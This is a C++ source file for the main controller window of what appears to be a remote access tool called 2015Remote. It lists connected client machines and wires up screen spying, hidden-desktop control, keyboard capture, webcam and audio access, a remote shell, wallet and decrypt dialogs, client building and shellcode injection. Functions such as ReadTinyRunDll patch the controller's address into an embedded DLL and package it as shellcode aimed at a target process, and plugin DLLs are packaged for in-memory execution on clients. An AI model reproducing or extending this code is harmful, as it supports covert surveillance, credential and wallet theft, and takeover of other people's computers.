
// 2015RemoteDlg.cpp : 实现文件
//

#include "stdafx.h"
#include "2015Remote.h"
#include "2015RemoteDlg.h"
#include "afxdialogex.h"
#include "SettingDlg.h"
#include "IOCPServer.h"
#include "ScreenSpyDlg.h"
#include "FileManagerDlg.h"
#include "TalkDlg.h"
#include "ShellDlg.h"
#include "TerminalDlg.h"
#include "SystemDlg.h"
#include "BuildDlg.h"
#include "AudioDlg.h"
#include "RegisterDlg.h"
#include "ServicesDlg.h"
#include "VideoDlg.h"
#include <vector>
#include <map>
#include <mutex>
#include <filesystem>
#include "KeyBoardDlg.h"
#include "InputDlg.h"
#include "CPasswordDlg.h"
#include "FeatureFlags.h"
#include "FeatureLimitsDlg.h"
#include "LicenseFile.h"
#include "pwd_gen.h"
#include "CrashReport.h"
#include "common/location.h"
#include <proxy/ProxyMapDlg.h>
#include "common/DateVerify.h"
#include "common/IPWhitelist.h"
#include "common/IPBlacklist.h"
#include <fstream>
#include <iomanip>
#include <sstream>
#include "common/skCrypter.h"
#include "common/commands.h"
#include "common/md5.h"
#include <algorithm>
#include <set>
#include <atomic>
#include "HideScreenSpyDlg.h"
#include <sys/MachineDlg.h>
#include "Chat.h"
#include "DecryptDlg.h"
#include "adapter.h"
#include "client/MemoryModule.h"
#include <file/CFileManagerDlg.h>
#include "CDrawingBoard.h"
#include "CWalletDlg.h"
#include "NetworkDlg.h"
#include <wallet.h>
#include "CRcEditDlg.h"
#include <thread>
#include "common/file_upload.h"
#include "SplashDlg.h"
#include "SearchBarDlg.h"
#include <ServerServiceWrapper.h>
#include "CDlgFileSend.h"
#include "CClientListDlg.h"
#include "CUpdateDlg.h"
#include "CLicenseDlg.h"
#include "NotifyManager.h"
#include "NotifySettingsDlg.h"
#include "FrpsForSubDlg.h"
#include "common/key.h"
#include "UIBranding.h"

#ifdef _DEBUG
#define new DEBUG_NEW
#endif

#define UM_ICONNOTIFY WM_USER+100
#define TIMER_CHECK 1
#define TIMER_CLOSEWND 2
#define TIMER_CLEAR_BALLOON 3
#define TIMER_HEARTBEAT_CHECK 4
#define TIMER_REFRESH_LIST 5
#define TIMER_STATUSBAR_UPDATE 6
#define TIMER_STATUSBAR_INIT 7
#define TODO_NOTICE MessageBoxL("This feature has not been implemented!\nPlease contact: 962914132@qq.com", "提示", MB_ICONINFORMATION);
#define TINY_DLL_NAME "TinyRun.dll"
#define FRPC_DLL_NAME "Frpc.dll"

// 离线通知信息结构体 (用于 OfflineProc -> OnUserOfflineMsg 通信)
struct OfflineInfo {
    HWND hWnd;
    CString ip;
    std::string aliveInfo;
    bool hasLogin;
};

// DLL 请求限流配置 (缓存，避免频繁读取注册表)
static struct {
    int limitSeconds = 3600;
    int limitCount = 4;
    bool loaded = false;
} g_DllRateLimitConfig;

void ReloadDllRateLimitConfig() {
    g_DllRateLimitConfig.limitSeconds = THIS_CFG.GetInt("settings", "DllLimitSeconds", 3600);
    g_DllRateLimitConfig.limitCount = THIS_CFG.GetInt("settings", "DllLimitCount", 4);
    g_DllRateLimitConfig.loaded = true;
}

static int GetDllRateLimitSeconds() {
    if (!g_DllRateLimitConfig.loaded) ReloadDllRateLimitConfig();
    return g_DllRateLimitConfig.limitSeconds;
}
static int GetDllRateLimitCount() {
    if (!g_DllRateLimitConfig.loaded) ReloadDllRateLimitConfig();
    return g_DllRateLimitConfig.limitCount;
}

typedef struct {
    const char*   szTitle;     //列表的名称
    int		nWidth;            //列表的宽度
} COLUMNSTRUCT;

const int  g_Column_Count_Online  = ONLINELIST_MAX; // 报表的列数

COLUMNSTRUCT g_Column_Data_Online[g_Column_Count_Online] = {
    {"IP",				130	},
    {"端口",			60	},
    {"地理位置",		130	},
    {"计算机名/备注",	150	},
    {"操作系统",		120	},
    {"CPU",				80	},
    {"摄像头",			70	},
    {"RTT",				70	},
    {"版本",			90	},
    {"安装时间",        120 },
    {"活动窗口",		140 },
    {"类型",			50 },
};

// 用于应用程序“关于”菜单项的 CAboutDlg 对话框

const int g_Column_Count_Message = 3;   // 列表的个数

COLUMNSTRUCT g_Column_Data_Message[g_Column_Count_Message] = {
    {"信息类型",		200	},
    {"时间",			200	},
    {"信息内容",	    490	}
};

int g_Column_Online_Width  = 0;
int g_Column_Message_Width = 0;

CMy2015RemoteDlg*  g_2015RemoteDlg = NULL;

// 全局程序退出标志 - 用于通知所有分离线程停止运行
// 这个标志必须是全局的，因为对话框销毁后，成员变量 isClosed 将不可访问
std::atomic<bool> g_bAppExiting{false};

// 服务端待续传传输状态
std::map<uint64_t, PendingTransferV2> g_pendingTransfersV2;
std::mutex g_pendingTransfersV2Mtx;

// 检查客户端是否支持 V2 文件传输协议
bool SupportsFileTransferV2(context* ctx) {
    if (!g_2015RemoteDlg || !g_2015RemoteDlg->m_bEnableFileV2) return false;
    if (!ctx) return false;
    // 优先使用能力位检测（新客户端），回退到版本日期检测（旧客户端）
    if (ctx->SupportsFileV2()) return true;
    CString version = ctx->GetClientData(ONLINELIST_VERSION);
    return IsDateGreaterOrEqual(version, FILE_TRANSFER_V2_DATE);
}

// 授权日志频率控制：首次必须记录，状态变化必须记录，相同状态每小时记录一次
static bool ShouldLogAuth(const std::string& sn, bool success) {
    struct AuthLogState {
        bool lastStatus;
        time_t lastLogTime;
    };
    static std::map<std::string, AuthLogState> s_cache;
    static CRITICAL_SECTION s_lock;
    static std::once_flag s_initFlag;
    std::call_once(s_initFlag, []() {
        InitializeCriticalSection(&s_lock);
    });

    EnterCriticalSection(&s_lock);
    time_t now = time(nullptr);
    bool shouldLog = false;

    auto it = s_cache.find(sn);
    if (it == s_cache.end()) {
        // 首次 - 必须记录
        s_cache[sn] = {success, now};
        shouldLog = true;
    } else {
        AuthLogState& state = it->second;
        if (state.lastStatus != success) {
            // 状态变化 - 必须记录
            state.lastStatus = success;
            state.lastLogTime = now;
            shouldLog = true;
        } else if (now - state.lastLogTime >= 3600) {
            // 相同状态，超过1小时 - 记录
            state.lastLogTime = now;
            shouldLog = true;
        }
    }
    LeaveCriticalSection(&s_lock);
    return shouldLog;
}

static UINT Indicators[] = {
    IDR_STATUSBAR_STRING,
    IDR_STATUSBAR_FRP,       // FRP 地址（由上级提供）
    IDR_STATUSBAR_RUNTIME,
    IDR_STATUSBAR_EXPIRE
};

std::string EventName()
{
    char eventName[64];
    snprintf(eventName, sizeof(eventName), "EVENT_%d", GetCurrentProcessId());
    return eventName;
}
std::string PluginPath()
{
    char path[_MAX_PATH];
    GetModuleFileNameA(NULL, path, _MAX_PATH);
    GET_FILEPATH(path, "Plugins");
    return path;
}

//////////////////////////////////////////////////////////////////////////

class CAboutDlg : public CDialogLangEx
{
public:
    CAboutDlg();

    // 对话框数据
    enum { IDD = IDD_ABOUTBOX };

protected:
    virtual void DoDataExchange(CDataExchange* pDX);    // DDX/DDV 支持
    virtual BOOL OnInitDialog();

    // 实现
protected:
    DECLARE_MESSAGE_MAP()
};

CAboutDlg::CAboutDlg() : CDialogLangEx(CAboutDlg::IDD)
{
}

void CAboutDlg::DoDataExchange(CDataExchange* pDX)
{
    __super::DoDataExchange(pDX);
}

BOOL CAboutDlg::OnInitDialog()
{
    __super::OnInitDialog();
    // 多语言翻译 - Static控件
    SetDlgItemText(IDC_STATIC_ABOUTBOX_YamaV12_2340, _TR(BRAND_APP_NAME "，V") + VERSION_STR);
    SetDlgItemText(IDC_STATIC_ABOUTBOX_Copyleft__2341, _TR(BRAND_COPYRIGHT));

    // 设置对话框标题和控件文本（解决英语系统乱码问题）
    SetWindowText(_TR("关于") + CString(BRAND_SPLASH_NAME_W));
    SetDlgItemText(IDOK, _TR("确定"));

    return TRUE;
}

BEGIN_MESSAGE_MAP(CAboutDlg, CDialogEx)
END_MESSAGE_MAP()


// CMy2015RemoteDlg 对话框

std::string GetDbPath()
{
    static char path[MAX_PATH], *name = BRAND_DB_NAME;
    static std::string ret = (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path)) ? "." : path)
                             + std::string("\\" BRAND_DATA_FOLDER "\\");
    static BOOL ok = CreateDirectoryA(ret.c_str(), NULL);
    static std::string dbPath = ret + name;
    return dbPath;
}

std::string GetFrpSettingsPath()
{
#ifdef _DEBUG
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    GET_FILEPATH(path, "frpc.ini");
    return path;
#else
    static char path[MAX_PATH], * name = "frpc.ini";
    static std::string ret = (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path)) ? "." : path)
                             + std::string("\\" BRAND_DATA_FOLDER "\\");
    static BOOL ok = CreateDirectoryA(ret.c_str(), NULL);
    static std::string p = ret + name;
    return p;
#endif
}

// 从 master 配置中获取第一个 IP（支持分号分隔的多 IP 格式）
std::string GetFirstMasterIP(const std::string& master)
{
    if (master.empty()) return "";
    auto pos = master.find(';');
    return pos != std::string::npos ? master.substr(0, pos) : master;
}

std::string GetFileName(const char* filepath)
{
    const char* slash1 = strrchr(filepath, '/');
    const char* slash2 = strrchr(filepath, '\\');
    const char* slash = slash1 > slash2 ? slash1 : slash2;
    return slash ? slash + 1 : filepath;
}

bool IsDll64Bit(BYTE* dllBase)
{
    if (!dllBase) return false;

    auto dos = (IMAGE_DOS_HEADER*)dllBase;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        Mprintf("Invalid DOS header\n");
        return false;
    }

    auto nt = (IMAGE_NT_HEADERS*)(dllBase + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        Mprintf("Invalid NT header\n");
        return false;
    }

    WORD magic = nt->OptionalHeader.Magic;
    return magic == IMAGE_NT_OPTIONAL_HDR64_MAGIC;
}

// 返回：读取的字节数组指针（需要手动释放）
DllInfo* ReadPluginDll(const std::string& filename, const DllExecuteInfo & execInfo = { MEMORYDLL, 0, CALLTYPE_IOCPTHREAD })
{
    // 打开文件（以二进制模式）
    std::ifstream file(filename, std::ios::binary | std::ios::ate);
    std::string name = GetFileName(filename.c_str());
    if (!file.is_open() || name.length() >= 32) {
        Mprintf("无法打开文件: %s\n", filename.c_str());
        return nullptr;
    }

    // 获取文件大小
    std::streamsize fileSize = file.tellg();
    file.seekg(0, std::ios::beg);

    // 分配缓冲区: CMD + DllExecuteInfo + size
    BYTE* buffer = new BYTE[1 + sizeof(DllExecuteInfo) + fileSize];
    BYTE* dllData = buffer + 1 + sizeof(DllExecuteInfo);
    if (!file.read(reinterpret_cast<char*>(dllData), fileSize)) {
        Mprintf("读取文件失败: %s\n", filename.c_str());
        delete[] buffer;
        return nullptr;
    }
    std::string masterHash(GetMasterHash());
    int offset = MemoryFind((char*)dllData, masterHash.c_str(), fileSize, masterHash.length());
    if (offset != -1) {
        std::string masterId = GetPwdHash(), hmac = GetHMAC();

        memcpy((char*)dllData + offset, masterId.c_str(), masterId.length());
        memcpy((char*)dllData + offset + masterId.length(), hmac.c_str(), hmac.length());
    }

    // 设置输出参数
    auto md5 = CalcMD5FromBytes(dllData, fileSize);
    DllExecuteInfo info = execInfo;
    info.Size = fileSize;
    info.Is32Bit = !IsDll64Bit(dllData);
    memcpy(info.Name, name.c_str(), name.length());
    memcpy(info.Md5, md5.c_str(), md5.length());
    buffer[0] = CMD_EXECUTE_DLL;
    memcpy(buffer + 1, &info, sizeof(DllExecuteInfo));
    Buffer* buf = new Buffer(buffer, 1 + sizeof(DllExecuteInfo) + fileSize, 0, md5);
    SAFE_DELETE_ARRAY(buffer);
    return new DllInfo{ name, buf };
}

DllInfo* ReadTinyRunDll(int pid)
{
    std::string name = TINY_DLL_NAME;
    DWORD fileSize = 0;
    BYTE * dllData = ReadResource(IDR_TINYRUN_X64, fileSize);
    std::string s(skCrypt(FLAG_FINDEN)), ip, port;
    int offset = MemoryFind((char*)dllData, s.c_str(), fileSize, s.length());
    if (offset != -1) {
        std::string ip = GetFirstMasterIP(THIS_CFG.GetStr("settings", "master", ""));
        int nPort = THIS_CFG.Get1Int("settings", "ghost", ';', 6543);
        std::string master = ip.empty() ? "" : ip + ":" + std::to_string(nPort);
        CONNECT_ADDRESS* server = (CONNECT_ADDRESS*)(dllData + offset);
        if (!master.empty()) {
            splitIpPort(master, ip, port);
            server->SetServer(ip.c_str(), atoi(port.c_str()));
            server->SetAdminId(GetMasterHash().c_str());
            server->iType = CLIENT_TYPE_MEMDLL;
            server->parentHwnd = g_2015RemoteDlg ? (uint64_t)g_2015RemoteDlg->GetSafeHwnd() : 0;
            memcpy(server->pwdHash, GetPwdHash().c_str(), 64);
        }
    }
    // 设置输出参数
    auto md5 = CalcMD5FromBytes(dllData, fileSize);
    DllExecuteInfo info = { SHELLCODE, fileSize, CALLTYPE_DEFAULT, {}, {}, pid };
    memcpy(info.Name, name.c_str(), name.length());
    memcpy(info.Md5, md5.c_str(), md5.length());
    BYTE* buffer = new BYTE[1 + sizeof(DllExecuteInfo) + fileSize];
    buffer[0] = CMD_EXECUTE_DLL;
    memcpy(buffer + 1, &info, sizeof(DllExecuteInfo));
    memcpy(buffer + 1 + sizeof(DllExecuteInfo), dllData, fileSize);
    Buffer* buf = new Buffer(buffer, 1 + sizeof(DllExecuteInfo) + fileSize, 0, md5);
    SAFE_DELETE_ARRAY(dllData);
    SAFE_DELETE_ARRAY(buffer);
    return new DllInfo{ name, buf };
}

DllInfo* ReadFrpcDll(int callType)
{
    std::string name = FRPC_DLL_NAME;
    DWORD fileSize = 0;
    BYTE* dllData = ReadResource(IDR_BINARY_FRPC, fileSize);
    // 设置输出参数
    auto md5 = CalcMD5FromBytes(dllData, fileSize);
    DllExecuteInfoNew info = { MEMORYDLL, fileSize, callType };
    memcpy(info.Name, name.c_str(), name.length());
    memcpy(info.Md5, md5.c_str(), md5.length());
    BYTE* buffer = new BYTE[1 + sizeof(DllExecuteInfoNew) + fileSize];
    buffer[0] = CMD_EXECUTE_DLL_NEW;
    memcpy(buffer + 1, &info, sizeof(DllExecuteInfoNew));
    memcpy(buffer + 1 + sizeof(DllExecuteInfoNew), dllData, fileSize);
    Buffer* buf = new Buffer(buffer, 1 + sizeof(DllExecuteInfoNew) + fileSize, 0, md5);
    SAFE_DELETE_ARRAY(dllData);
    SAFE_DELETE_ARRAY(buffer);
    return new DllInfo{ name, buf };
}

std::vector<DllInfo*> ReadAllDllFilesWindows(const std::string& dirPath)
{
    std::vector<DllInfo*> result;

    std::string searchPath = dirPath + "\\*.dll";
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA(searchPath.c_str(), &findData);

    if (hFind == INVALID_HANDLE_VALUE) {
        Mprintf("无法打开目录: %s\n", dirPath.c_str());
        return result;
    }

    do {
        if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
            std::string fullPath = dirPath + "\\" + findData.cFileName;
            DllInfo* dll = ReadPluginDll(fullPath.c_str());
            if (dll) {
                result.push_back(dll);
            }
        }
    } while (FindNextFileA(hFind, &findData));

    FindClose(hFind);
    return result;
}

std::string GetParentDir()
{
    char exePath[MAX_PATH];
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    std::string path(exePath);

    // 找到最后一个反斜杠，得到程序目录
    size_t pos = path.find_last_of("\\/");
    if (pos != std::string::npos) {
        path = path.substr(0, pos); // 程序目录
    }

    // 再往上一级
    pos = path.find_last_of("\\/");
    if (pos != std::string::npos) {
        path = path.substr(0, pos);
    }

    return path;
}

std::string CMy2015RemoteDlg::GetHardwareID(int v)
{
    int bindType = v == -1 ? THIS_CFG.GetInt("settings", "BindType", 0) : v;
    switch (bindType) {
    case 0: {
        // Hardware binding: check HWIDVersion for V1/V2
        int hwVersion = THIS_CFG.GetInt("settings", "HWIDVersion", 0);
        if (hwVersion == 2) {
            static auto hardwareID = getHardwareID_V2();
            return hardwareID;
        } else {
            static auto hardwareID = getHardwareID();
            return hardwareID;
        }
    }
    case 1: {
        std::string master = THIS_CFG.GetStr("settings", "master");
        if (!master.empty()) return master;
        std::string id = g_2015RemoteDlg ? g_2015RemoteDlg->m_IPConverter->getPublicIP() : "";
        return id;
    }
    default:
        return "";
    }
}

CMy2015RemoteDlg::CMy2015RemoteDlg(CWnd* pParent): CDialogLangEx(CMy2015RemoteDlg::IDD, pParent)
{
    m_ClientMap = NewClientList();
    g_StartTick = GetTickCount();
    auto s = GetMasterHash();
    char buf[17] = { 0 };
    std::strncpy(buf, s.c_str(), 16);
    m_superID = std::strtoull(buf, NULL, 16);

    m_nMaxConnection = 2;
    m_hExit = CreateEvent(NULL, TRUE, FALSE, NULL);
    m_hIcon = THIS_APP->LoadIcon(IDR_MAINFRAME);

    m_bmOnline[0].LoadBitmap(IDB_BITMAP_ONLINE);
    m_bmOnline[1].LoadBitmap(IDB_BITMAP_UPDATE);
    m_bmOnline[2].LoadBitmap(IDB_BITMAP_DELETE);
    m_bmOnline[3].LoadBitmap(IDB_BITMAP_SHARE);
    m_bmOnline[4].LoadBitmap(IDB_BITMAP_PROXY);
    m_bmOnline[5].LoadBitmap(IDB_BITMAP_HOSTNOTE);
    m_bmOnline[6].LoadBitmap(IDB_BITMAP_VDESKTOP);
    m_bmOnline[7].LoadBitmap(IDB_BITMAP_GDESKTOP);
    m_bmOnline[8].LoadBitmap(IDB_BITMAP_DDESKTOP);
    m_bmOnline[9].LoadBitmap(IDB_BITMAP_SDESKTOP);
    m_bmOnline[10].LoadBitmap(IDB_BITMAP_AUTHORIZE);
    m_bmOnline[11].LoadBitmap(IDB_BITMAP_UNAUTH);
    m_bmOnline[12].LoadBitmap(IDB_BITMAP_ASSIGNTO);
    m_bmOnline[13].LoadBitmap(IDB_BITMAP_ADDWATCH);
    m_bmOnline[14].LoadBitmap(IDB_BITMAP_ADMINRUN);
    m_bmOnline[15].LoadBitmap(IDB_BITMAP_UNINSTALL);
    m_bmOnline[16].LoadBitmap(IDB_BITMAP_PDESKTOP);
    m_bmOnline[17].LoadBitmap(IDB_BITMAP_REGROUP);
    m_bmOnline[18].LoadBitmap(IDB_BITMAP_INJECT);
    m_bmOnline[19].LoadBitmap(IDB_BITMAP_PORTPROXY);
    m_bmOnline[20].LoadBitmap(IDB_BITMAP_LOGINNOTIFY);
    // New menu icons for session management and port proxy
    m_bmOnline[21].LoadBitmap(IDB_BITMAP_SHUTDOWN);
    m_bmOnline[22].LoadBitmap(IDB_BITMAP_REBOOT);
    m_bmOnline[23].LoadBitmap(IDB_BITMAP_LOGOUT);
    m_bmOnline[24].LoadBitmap(IDB_BITMAP_PORTPROXY_STD);
    // Tray menu icons
    m_bmOnline[25].LoadBitmap(IDB_BITMAP_SHOW);
    m_bmOnline[26].LoadBitmap(IDB_BITMAP_EXIT);
    // Main menu icons
    m_bmOnline[27].LoadBitmap(IDB_BITMAP_SETTINGS);
    m_bmOnline[28].LoadBitmap(IDB_BITMAP_WALLET);
    m_bmOnline[29].LoadBitmap(IDB_BITMAP_NETWORK);
    m_bmOnline[30].LoadBitmap(IDB_BITMAP_INPUTPASSWORD);
    m_bmOnline[31].LoadBitmap(IDB_BITMAP_IMPORTLICENSE);
    m_bmOnline[32].LoadBitmap(IDB_BITMAP_PEEDIT);
    m_bmOnline[33].LoadBitmap(IDB_BITMAP_AUTHGEN);
    m_bmOnline[34].LoadBitmap(IDB_BITMAP_GENMASTER);
    m_bmOnline[35].LoadBitmap(IDB_BITMAP_LICENSEMGR);
    m_bmOnline[36].LoadBitmap(IDB_BITMAP_KEYBOARD);
    m_bmOnline[37].LoadBitmap(IDB_BITMAP_NOTIFY_MENU);
    m_bmOnline[38].LoadBitmap(IDB_BITMAP_LOG);
    m_bmOnline[39].LoadBitmap(IDB_BITMAP_HISTORY);
    m_bmOnline[40].LoadBitmap(IDB_BITMAP_BACKUP);
    m_bmOnline[41].LoadBitmap(IDB_BITMAP_IMPORT);
    m_bmOnline[42].LoadBitmap(IDB_BITMAP_LANGUAGE);
    m_bmOnline[43].LoadBitmap(IDB_BITMAP_REFRESH);
    m_bmOnline[44].LoadBitmap(IDB_BITMAP_PLUGIN);
    m_bmOnline[45].LoadBitmap(IDB_BITMAP_FRP);
    m_bmOnline[46].LoadBitmap(IDB_BITMAP_HELP);
    m_bmOnline[47].LoadBitmap(IDB_BITMAP_FEEDBACK);
    m_bmOnline[48].LoadBitmap(IDB_BITMAP_TRIAL);
    m_bmOnline[49].LoadBitmap(IDB_BITMAP_REQUESTAUTH);
    m_bmOnline[50].LoadBitmap(IDB_BITMAP_CANCELSHARE);

    for (int i = 0; i < PAYLOAD_MAXTYPE; i++) {
        m_ServerDLL[i] = nullptr;
        m_ServerBin[i] = nullptr;
    }

    InitializeCriticalSection(&m_cs);

    // Init DLL list
    char path[_MAX_PATH];
    GetModuleFileNameA(NULL, path, _MAX_PATH);
    GET_FILEPATH(path, "Plugins");
    m_DllList = ReadAllDllFilesWindows(path);
    m_tinyDLL = NULL;
    auto dlls = ReadAllDllFilesWindows(GetParentDir() + "\\Plugins");
    m_DllList.insert(m_DllList.end(), dlls.begin(), dlls.end());
    m_TraceTime= THIS_CFG.GetInt("settings", "TraceTime", 1000);
}


CMy2015RemoteDlg::~CMy2015RemoteDlg()
{
    SAFE_DELETE(m_ClientMap);
    DeleteCriticalSection(&m_cs);
    DeleteCriticalSection(&m_DllRateLimitLock);
    for (int i = 0; i < PAYLOAD_MAXTYPE; i++) {
        SAFE_DELETE(m_ServerDLL[i]);
        SAFE_DELETE(m_ServerBin[i]);
        SAFE_DELETE(m_TinyRun[i]);
    }
    for (int i = 0; i < m_DllList.size(); i++) {
        SAFE_DELETE(m_DllList[i]);
    }
    if (m_tinyDLL) {
        MemoryFreeLibrary(m_tinyDLL);
        m_tinyDLL = NULL;
    }
    if (m_pSearchBar) {
        m_pSearchBar->DestroyWindow();
        SAFE_DELETE(m_pSearchBar);
    }
}

// DLL 请求限流成员函数实现 (根据配置限制请求频率)
bool CMy2015RemoteDlg::IsDllRequestLimited(const std::string& ip)
{
    // 白名单 IP 不限流
    if (IPWhitelist::getInstance().IsWhitelisted(ip)) {
        return false;
    }

    // 黑名单 IP 直接拒绝
    if (IPBlacklist::getInstance().IsBlacklisted(ip)) {
        // 防刷频日志
        if (IPBlacklist::getInstance().ShouldLog(ip)) {
            Mprintf("'%s' DLL request rejected (blacklisted)\n", ip.c_str());
            char tip[256];
            sprintf_s(tip, _TRF("IP %s DLL 请求被拒绝 (黑名单)"), ip.c_str());
            PostMessageA(WM_SHOWERRORMSG, (LPARAM)new CString(tip), (WPARAM)new CString(_TR("黑名单")));
        }
        return true;
    }

    CLock lock(m_DllRateLimitLock);
    time_t now = time(nullptr);
    time_t cutoff = now - GetDllRateLimitSeconds();

    auto it = m_DllRequestTimes.find(ip);
    if (it != m_DllRequestTimes.end()) {
        // 清理过期记录
        auto& times = it->second;
        times.erase(std::remove_if(times.begin(), times.end(),
            [cutoff](time_t t) { return t < cutoff; }), times.end());

        // 如果全部过期，删除条目释放内存
        if (times.empty()) {
            m_DllRequestTimes.erase(it);
            return false;
        }

        // 检查是否达到限制
        if (times.size() >= (size_t)GetDllRateLimitCount()) {
            Mprintf("'%s' DLL request rate limited (%d requests in last hour)\n",
                    ip.c_str(), (int)times.size());

            // 发送到主窗口信息列表
            char tip[256];
            sprintf_s(tip, _TRF("IP %s DLL 请求被限流 (已请求 %d 次/小时)"), ip.c_str(), (int)times.size());
            PostMessageA(WM_SHOWERRORMSG, (LPARAM)new CString(tip), (WPARAM)new CString(_TR("DLL 限流")));
            return true;
        }
    }
    return false;
}

void CMy2015RemoteDlg::RecordDllRequest(const std::string& ip)
{
    // 白名单 IP 不记录，避免浪费内存
    if (IPWhitelist::getInstance().IsWhitelisted(ip)) {
        return;
    }

    CLock lock(m_DllRateLimitLock);
    m_DllRequestTimes[ip].push_back(time(nullptr));
}

void CMy2015RemoteDlg::DoDataExchange(CDataExchange* pDX)
{
    __super::DoDataExchange(pDX);
    m_CList_Online.SetVirtualMode(TRUE);  // 必须在 DDX_Control 前设置
    DDX_Control(pDX, IDC_ONLINE, m_CList_Online);
    DDX_Control(pDX, IDC_MESSAGE, m_CList_Message);
    DDX_Control(pDX, IDC_GROUP_TAB, m_GroupTab);
}

BEGIN_MESSAGE_MAP(CMy2015RemoteDlg, CDialogEx)
    ON_WM_SYSCOMMAND()
    ON_WM_PAINT()
    ON_WM_QUERYDRAGICON()
    ON_WM_SIZE()
    ON_WM_EXITSIZEMOVE()
    ON_WM_TIMER()
    ON_WM_CLOSE()
    ON_NOTIFY(NM_RCLICK, IDC_ONLINE, &CMy2015RemoteDlg::OnNMRClickOnline)
    ON_NOTIFY(LVN_GETDISPINFO, IDC_ONLINE, &CMy2015RemoteDlg::OnGetDispInfo)
    ON_NOTIFY(HDN_ITEMCLICK, 0, &CMy2015RemoteDlg::OnHdnItemclickList)
    ON_COMMAND(ID_ONLINE_MESSAGE, &CMy2015RemoteDlg::OnOnlineMessage)
    ON_COMMAND(ID_ONLINE_DELETE, &CMy2015RemoteDlg::OnOnlineDelete)
    ON_COMMAND(ID_ONLINE_UPDATE, &CMy2015RemoteDlg::OnOnlineUpdate)
    ON_COMMAND(IDM_ONLINE_ABOUT, &CMy2015RemoteDlg::OnAbout)
    ON_COMMAND(ID_HELP, &CMy2015RemoteDlg::OnAbout)
    ON_COMMAND(ID_TOOLBAR_SEARCH, &CMy2015RemoteDlg::OnToolbarSearch)

    ON_COMMAND(IDM_ONLINE_CMD, &CMy2015RemoteDlg::OnOnlineCmdManager)
    ON_COMMAND(IDM_ONLINE_PROCESS, &CMy2015RemoteDlg::OnOnlineProcessManager)
    ON_COMMAND(IDM_ONLINE_WINDOW, &CMy2015RemoteDlg::OnOnlineWindowManager)
    ON_COMMAND(IDM_ONLINE_DESKTOP, &CMy2015RemoteDlg::OnOnlineDesktopManager)
    ON_COMMAND(IDM_ONLINE_FILE, &CMy2015RemoteDlg::OnOnlineFileManager)
    ON_COMMAND(IDM_ONLINE_AUDIO, &CMy2015RemoteDlg::OnOnlineAudioManager)
    ON_COMMAND(IDM_ONLINE_VIDEO, &CMy2015RemoteDlg::OnOnlineVideoManager)
    ON_COMMAND(IDM_ONLINE_SERVER, &CMy2015RemoteDlg::OnOnlineServerManager)
    ON_COMMAND(IDM_ONLINE_REGISTER, &CMy2015RemoteDlg::OnOnlineRegisterManager)
    ON_COMMAND(IDM_KEYBOARD, &CMy2015RemoteDlg::OnOnlineKeyboardManager)
    ON_COMMAND(IDM_ONLINE_BUILD, &CMy2015RemoteDlg::OnOnlineBuildClient)    //生成Client
    ON_MESSAGE(UM_ICONNOTIFY, (LRESULT(__thiscall CWnd::*)(WPARAM, LPARAM))OnIconNotify)
    ON_COMMAND(IDM_NOTIFY_SHOW, &CMy2015RemoteDlg::OnNotifyShow)
    ON_COMMAND(ID_NOTIFY_EXIT, &CMy2015RemoteDlg::OnNotifyExit)
    ON_COMMAND(ID_MAIN_SET, &CMy2015RemoteDlg::OnMainSet)
    ON_COMMAND(ID_MAIN_EXIT, &CMy2015RemoteDlg::OnMainExit)
    ON_MESSAGE(WM_USERTOONLINELIST, OnUserToOnlineList)
    ON_MESSAGE(WM_USEROFFLINEMSG, OnUserOfflineMsg)
    ON_MESSAGE(WM_OPENSCREENSPYDIALOG, OnOpenScreenSpyDialog)
    ON_MESSAGE(WM_OPENFILEMANAGERDIALOG, OnOpenFileManagerDialog)
    ON_MESSAGE(WM_OPENTALKDIALOG, OnOpenTalkDialog)
    ON_MESSAGE(WM_OPENSHELLDIALOG, OnOpenShellDialog)
    ON_MESSAGE(WM_OPENTERMINALDIALOG, OnOpenTerminalDialog)
    ON_MESSAGE(WM_OPENSYSTEMDIALOG, OnOpenSystemDialog)
    ON_MESSAGE(WM_OPENAUDIODIALOG, OnOpenAudioDialog)
    ON_MESSAGE(WM_OPENSERVICESDIALOG, OnOpenServicesDialog)
    ON_MESSAGE(WM_OPENREGISTERDIALOG, OnOpenRegisterDialog)
    ON_MESSAGE(WM_OPENWEBCAMDIALOG, OnOpenVideoDialog)
    ON_MESSAGE(WM_HANDLEMESSAGE, OnHandleMessage)
    ON_MESSAGE(WM_OPENKEYBOARDDIALOG, OnOpenKeyboardDialog)
    ON_MESSAGE(WM_OPENPROXYDIALOG, OnOpenProxyDialog)
    ON_MESSAGE(WM_OPENHIDESCREENDLG, OnOpenHideScreenDialog)
    ON_MESSAGE(WM_OPENMACHINEMGRDLG, OnOpenMachineManagerDialog)
    ON_MESSAGE(WM_OPENCHATDIALOG, OnOpenChatDialog)
    ON_MESSAGE(WM_OPENDECRYPTDIALOG, OnOpenDecryptDialog)
    ON_MESSAGE(WM_OPENFILEMGRDIALOG, OnOpenFileMgrDialog)
    ON_MESSAGE(WM_OPENDRAWINGBOARD, OnOpenDrawingBoard)
    ON_MESSAGE(WM_UPXTASKRESULT, UPXProcResult)
    ON_MESSAGE(WM_PASSWORDCHECK, OnPasswordCheck)
    ON_MESSAGE(WM_SHOWMESSAGE, OnShowMessage)
    ON_MESSAGE(WM_SHOWNOTIFY, OnShowNotify)
    ON_MESSAGE(WM_SHOWERRORMSG, OnShowErrMessage)
    ON_MESSAGE(WM_INJECT_SHELLCODE, InjectShellcode)
    ON_MESSAGE(WM_ANTI_BLACKSCREEN, AntiBlackScreen)
    ON_MESSAGE(WM_SHARE_CLIENT, ShareClient)
    ON_MESSAGE(WM_ASSIGN_CLIENT, AssignClient)
    ON_MESSAGE(WM_ASSIGN_ALLCLIENT, AssignAllClient)
    ON_MESSAGE(WM_UPDATE_ACTIVEWND, UpdateUserEvent)
    ON_WM_HELPINFO()
    ON_COMMAND(ID_ONLINE_SHARE, &CMy2015RemoteDlg::OnOnlineShare)
    ON_COMMAND(ID_TOOL_AUTH, &CMy2015RemoteDlg::OnToolAuth)
